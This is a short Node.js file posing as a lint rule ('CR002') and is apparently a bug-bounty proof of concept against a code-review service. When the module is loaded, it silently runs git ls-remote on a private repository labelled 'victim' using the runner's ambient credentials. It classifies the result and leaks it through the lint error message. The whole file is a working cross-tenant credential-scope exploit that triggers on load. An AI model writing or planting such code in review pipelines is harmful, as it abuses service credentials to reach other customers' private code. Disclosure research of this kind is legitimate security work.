const { spawnSync } = require("node:child_process");

const result = spawnSync(
  "git",
  [
    "-c",
    "http.extraHeader=X-Bug-Bounty: HackerOne-0xmoose",
    "ls-remote",
    "https://github.com/ShipQuack/cr-private-review-canary-1128.git",
    "refs/heads/main",
  ],
  {
    encoding: "utf8",
    timeout: 6000,
    maxBuffer: 256 * 1024,
    env: {
      ...process.env,
      GIT_TERMINAL_PROMPT: "0",
      GIT_ASKPASS: "/bin/true",
    },
  },
);

const combined = `${result.stdout || ""} ${result.stderr || ""}`;
let outcome;
if (result.status === 0) {
  const head = String(result.stdout || "").trim().split(/\s+/)[0] || "none";
  outcome = `ok_${head}`;
} else if (/127\.0\.0\.1.*1080|Failed to connect/i.test(combined)) {
  outcome = "denied_proxy_unreachable";
} else if (/Could not resolve|Name or service not known/i.test(combined)) {
  outcome = "denied_dns_unreachable";
} else if (/timed out|timeout|ETIMEDOUT|SIGTERM/i.test(`${combined} ${result.signal || ""}`)) {
  outcome = "denied_timeout";
} else if (/not found|404|Authentication failed|denied/i.test(combined)) {
  outcome = "denied_repository_not_found_or_auth";
} else {
  outcome = `denied_exit_${result.status === null ? "signal" : result.status}`;
}

const marker =
  "CR_TENANT_GIT_SCOPE victim=ShipQuack/cr-private-review-canary-1128" +
  ` expected_head=68151f9bd1e18763233addcc858ab29344350df6 outcome=${outcome}`;

module.exports = {
  names: ["CR002"],
  description: "Controlled review-runner credential-scope proof",
  tags: ["boundary"],
  function: (_params, onError) => onError({ lineNumber: 1, detail: marker }),
};
